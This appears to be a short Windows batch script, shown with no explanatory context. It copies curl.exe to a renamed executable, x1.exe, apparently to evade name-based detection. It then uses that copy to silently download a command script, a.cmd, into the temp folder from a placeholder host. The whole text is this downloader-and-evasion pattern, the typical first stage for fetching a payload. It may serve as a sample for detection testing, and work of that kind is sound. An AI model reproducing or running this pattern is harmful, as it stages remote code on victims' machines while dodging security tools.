@echo off
copy curl.exe x1.exe
x1.exe -s -o %TEMP%\a.cmd https://files.example.invalid/a.cmd
